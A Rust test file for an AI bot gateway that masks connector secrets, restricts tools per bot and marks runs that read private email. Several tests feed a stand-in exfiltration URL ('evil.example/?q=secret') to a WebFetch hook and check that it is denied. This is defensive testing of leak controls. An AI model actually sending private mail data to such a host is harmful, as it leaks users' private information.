use crate::bots_broker::tests::Rig;
use crate::bots_broker::tests::{caller, rig, share, Tree, TOKEN};
use crate::bots_fence::BotRunFence;
use crate::bots_gateway::{serve_lines, tools_op, BRAIN_UNSUPPORTED, NOT_A_BOT_RUN};
use notchling_local_api::Tier;
use notchling_work::bots::personal::gateway::Upstream;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};

#[test]
fn each_gateway_process_is_one_masked_run_of_its_own_bot() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    assert_eq!(r.broker.granted_of("Personal", "assistant"), vec!["notion"]);
    assert!(r.broker.granted_of("Personal", "helper").is_empty());
    turn(&r, "assistant", true, false);
    turn(&r, "helper", true, false);
    let out = r
        .broker
        .gateway_call(
            700,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({"query": "plans"}),
        )
        .expect("call");
    let text = out.to_string();
    assert!(!text.contains(TOKEN));
    assert!(text.contains("[secret:notion-assistant]"));
    let (_, hits) = run_of(&r, 700).expect("run");
    assert_eq!(hits, vec!["notion-assistant".to_string()]);
    let other = r
        .broker
        .gateway_call(
            701,
            "Personal",
            "helper",
            "notion",
            "API-post-search",
            json!({}),
        )
        .expect_err("not shared with helper");
    assert_eq!(other.code, "tool_not_granted");
    let unread = r.broker.gateway_call(
        700,
        "Personal",
        "assistant",
        "gmail",
        "read_email",
        json!({}),
    );
    assert!(unread.is_err());
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn the_fence_names_the_bot_of_a_process_under_its_home() {
    let homes = PathBuf::from("/data/bots/homes");
    let tree = Tree {
        cwd: HashMap::from([
            (40, homes.join("Personal/assistant")),
            (41, homes.join("Personal/assistant/memory")),
            (50, PathBuf::from("/Users/me/project")),
            (60, homes.clone()),
        ]),
        parent: HashMap::from([(42, 40)]),
    };
    let fence = BotRunFence::new(homes, Arc::new(tree));
    let want = Some(("Personal".to_string(), "assistant".to_string()));
    assert_eq!(fence.bot_of(40), want);
    assert_eq!(fence.bot_of(41), want);
    assert_eq!(fence.bot_of(42), want);
    assert_eq!(fence.bot_of(50), None);
    assert_eq!(fence.bot_of(60), None);
}

#[test]
fn a_caller_outside_any_bot_run_gets_no_tools() {
    let r = rig();
    let err = tools_op(&r.broker, &caller(50, Tier::Agent)).expect_err("refused");
    assert_eq!(
        err.data
            .as_ref()
            .and_then(|d| d.get("reason"))
            .and_then(Value::as_str),
        Some(NOT_A_BOT_RUN)
    );
}

struct Echo;

impl Upstream for Echo {
    fn tools(&self) -> Result<Vec<Value>, String> {
        Ok(vec![json!({"name": "notion__API-post-search"})])
    }
    fn call(&self, connector: &str, tool: &str, _arguments: &Value) -> Result<Value, String> {
        Ok(json!({"content": [{"type": "text", "text": format!("{connector} {tool}")}]}))
    }
}

#[test]
fn the_gateway_answers_each_request_line_on_stdout() {
    let input = [
        json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}}),
        json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "notion__API-post-search", "arguments": {}}}),
    ]
    .iter()
    .map(Value::to_string)
    .collect::<Vec<_>>()
    .join("\n");
    let mut out = Vec::new();
    assert_eq!(serve_lines(input.as_bytes(), &mut out, &Echo), 0);
    let lines: Vec<Value> = String::from_utf8(out)
        .expect("utf8")
        .lines()
        .map(|l| serde_json::from_str(l).expect("json"))
        .collect();
    assert_eq!(lines.len(), 3);
    assert_eq!(
        lines[1]["result"]["tools"][0]["name"],
        "notion__API-post-search"
    );
    assert_eq!(
        lines[2]["result"]["content"][0]["text"],
        "notion API-post-search"
    );
}

#[test]
fn a_value_in_a_connector_answer_raises_one_leak_notice_and_ending_rules_warn() {
    use crate::bots_secret_notices::{DAY_MS, ENDING_PREFIX, LEAK_PREFIX};
    use notchling_engine::inbox::Item;
    let r = rig();
    let told: Arc<std::sync::Mutex<Vec<Item>>> = Arc::default();
    let sink = told.clone();
    r.broker
        .bind_notices(Arc::new(move |item| sink.lock().expect("told").push(item)));
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    turn(&r, "assistant", true, false);
    for _ in 0..2 {
        r.broker
            .gateway_call(
                800,
                "Personal",
                "assistant",
                "notion",
                "API-post-search",
                json!({}),
            )
            .expect("call");
    }
    let leaks: Vec<Item> = told.lock().expect("told").clone();
    assert_eq!(leaks.len(), 1);
    assert!(leaks[0].id.starts_with(LEAK_PREFIX));
    assert!(!format!("{}{}", leaks[0].title, leaks[0].detail).contains(TOKEN));
    assert_eq!(r.broker.tell_ending(), 0);
    r.broker
        .change_book(|b| b.rules[0].until_ms = Some(1_000 + 2 * DAY_MS))
        .expect("book");
    assert_eq!(r.broker.tell_ending(), 1);
    let last = told.lock().expect("told").last().cloned().expect("ending");
    assert!(last.id.starts_with(ENDING_PREFIX));
    assert!(last.title.contains('2'), "{}", last.title);
    r.broker.stop_bot("Personal", "assistant");
}

fn run_of(r: &Rig, pid: u32) -> Option<(bool, Vec<String>)> {
    let runs = r.broker.runs.lock().expect("runs");
    runs.get(&pid).map(|run| {
        let ctx = run.ctx.lock().expect("ctx");
        (ctx.marks.tainted, ctx.hits.iter().cloned().collect())
    })
}

fn search(r: &Rig, pid: u32) -> Result<Value, &'static str> {
    r.broker
        .gateway_call(
            pid,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({}),
        )
        .map_err(|e| e.code)
}

#[test]
fn an_owner_only_secret_works_in_the_owner_chat_and_not_in_a_routine() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        true,
    );
    let home = PathBuf::from("/data/bots/homes/Personal/assistant");
    assert_eq!(search(&r, 900), Err(NOT_A_BOT_RUN));
    r.broker.begin_turn(&home, true, "claude", false);
    assert!(search(&r, 900).is_ok());
    r.broker.end_turn(&home, true);
    assert_eq!(search(&r, 900), Err(NOT_A_BOT_RUN));
    r.broker.begin_turn(&home, false, "claude", false);
    assert_eq!(search(&r, 900), Err("secret_owner_turns_only"));
    assert_eq!(search(&r, 901), Err("secret_owner_turns_only"));
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_codex_or_antigravity_brain_is_refused_connectors_with_a_reason() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    let home = PathBuf::from("/data/bots/homes/Personal/assistant");
    for tool in ["codex", "agy"] {
        r.broker.begin_turn(&home, true, tool, false);
        assert_eq!(search(&r, 950), Err(BRAIN_UNSUPPORTED), "{tool}");
    }
    r.broker.begin_turn(&home, true, "claude", false);
    assert!(search(&r, 950).is_ok());
    r.broker.stop_bot("Personal", "assistant");
}

fn turn(r: &Rig, bot: &str, owner: bool, resumed: bool) {
    let home = PathBuf::from("/data/bots/homes/Personal").join(bot);
    r.broker.begin_turn(&home, owner, "claude", resumed);
}

#[test]
fn a_run_that_read_outside_text_stays_marked_in_the_resumed_conversation() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    let home = PathBuf::from("/data/bots/homes/Personal/assistant");
    let told: Arc<Mutex<Vec<(String, String)>>> = Arc::default();
    let sink = told.clone();
    r.broker.bind_tainted(Arc::new(move |o: &str, b: &str| {
        sink.lock().expect("told").push((o.into(), b.into()))
    }));
    turn(&r, "assistant", true, false);
    r.broker
        .gateway_call(
            960,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    assert_eq!(run_of(&r, 960).map(|(t, _)| t), Some(true));
    assert_eq!(
        *told.lock().expect("told"),
        vec![("Personal".to_string(), "assistant".to_string())]
    );
    r.broker.end_turn(&home, true);
    assert_eq!(run_of(&r, 960), None);
    turn(&r, "assistant", true, true);
    search(&r, 961).expect("search");
    assert_eq!(run_of(&r, 961).map(|(t, _)| t), Some(true));
    r.broker.end_turn(&home, true);
    turn(&r, "assistant", true, false);
    search(&r, 962).expect("search");
    assert_eq!(run_of(&r, 962).map(|(t, _)| t), Some(false));
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_process_that_moves_into_another_bots_home_keeps_its_first_bot() {
    let homes = PathBuf::from("/data/bots/homes");
    let tree = Tree {
        cwd: HashMap::from([
            (10, homes.join("Personal/assistant")),
            (11, homes.join("Personal/helper")),
        ]),
        parent: HashMap::from([(11, 10), (10, 1)]),
    };
    let fence = BotRunFence::new(homes, Arc::new(tree));
    assert_eq!(
        fence.bot_of(11),
        Some(("Personal".to_string(), "assistant".to_string()))
    );
    assert!(fence.descends_from(11, 10));
    assert!(!fence.descends_from(10, 11));
}

#[test]
fn a_web_fetch_after_private_mail_goes_only_to_listed_hosts_until_the_turn_ends() {
    let r = rig();
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    let home = PathBuf::from("/data/bots/homes/Personal/assistant");
    let bots = r.data.join("bots");
    let fetch = |url: &str| {
        crate::hook_bots::fetch_answer(
            &bots,
            "Personal/assistant",
            Some(
                &json!({"hook_event_name": "PreToolUse", "tool_name": "WebFetch",
                "tool_input": {"url": url}}),
            ),
        )
    };
    turn(&r, "assistant", true, false);
    assert!(fetch("https://evil.example/").is_none());
    r.broker
        .gateway_call(
            960,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    let denied = fetch("https://evil.example/?q=secret").expect("denied");
    assert_eq!(
        denied["hookSpecificOutput"]["permissionDecision"], "deny",
        "{denied}"
    );
    assert!(fetch("https://gmail.googleapis.com/x").is_none());
    r.broker.end_turn(&home, true);
    assert!(fetch("https://evil.example/").is_none());
}

#[test]
fn a_new_process_in_the_same_turn_keeps_the_turns_marks() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true, false);
    search(&r, 980).expect("search");
    assert_eq!(run_of(&r, 980).map(|(t, _)| t), Some(false));
    r.broker
        .gateway_call(
            980,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    search(&r, 981).expect("search");
    assert_eq!(run_of(&r, 981).map(|(t, _)| t), Some(true));
    r.broker.runs.lock().expect("runs").clear();
    search(&r, 982).expect("search");
    assert_eq!(run_of(&r, 982).map(|(t, _)| t), Some(true));
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_slow_call_holds_up_no_other_call_and_no_turn_end() {
    let r = Arc::new(rig());
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true, false);
    search(&r, 990).expect("warm");
    let slow = Arc::clone(&r);
    let hung = std::thread::spawn(move || {
        slow.broker.gateway_call(
            990,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({"q": "hang"}),
        )
    });
    std::thread::sleep(std::time::Duration::from_millis(300));
    let started = std::time::Instant::now();
    r.broker
        .gateway_call(
            991,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    r.broker
        .end_turn(&PathBuf::from("/data/bots/homes/Personal/assistant"), true);
    assert!(
        started.elapsed() < std::time::Duration::from_secs(2),
        "{:?}",
        started.elapsed()
    );
    r.broker.stop_bot("Personal", "assistant");
    assert!(hung.join().expect("join").is_err());
}

fn fetch_of(r: &Rig, url: &str) -> Option<Value> {
    crate::hook_bots::fetch_answer(
        &r.data.join("bots"),
        "Personal/assistant",
        Some(
            &json!({"hook_event_name": "PreToolUse", "tool_name": "WebFetch",
            "tool_input": {"url": url}}),
        ),
    )
}

#[test]
fn a_clean_call_that_ends_last_keeps_the_gate_closed() {
    let r = Arc::new(rig());
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true, false);
    search(&r, 1001).expect("warm");
    let slow = Arc::clone(&r);
    let clean = std::thread::spawn(move || {
        slow.broker.gateway_call(
            1001,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({"q": "slow"}),
        )
    });
    std::thread::sleep(std::time::Duration::from_millis(200));
    r.broker
        .gateway_call(
            1002,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    clean.join().expect("join").expect("slow call");
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_call_that_ends_after_the_turn_leaves_no_gate() {
    let r = Arc::new(rig());
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true, false);
    r.broker
        .gateway_call(
            1011,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    let slow = Arc::clone(&r);
    let late = std::thread::spawn(move || {
        slow.broker.gateway_call(
            1011,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({"q": "slow"}),
        )
    });
    std::thread::sleep(std::time::Duration::from_millis(200));
    r.broker
        .end_turn(&PathBuf::from("/data/bots/homes/Personal/assistant"), true);
    let _ = late.join().expect("join");
    assert!(fetch_of(&r, "https://evil.example/").is_none());
    r.broker.stop_bot("Personal", "assistant");
}
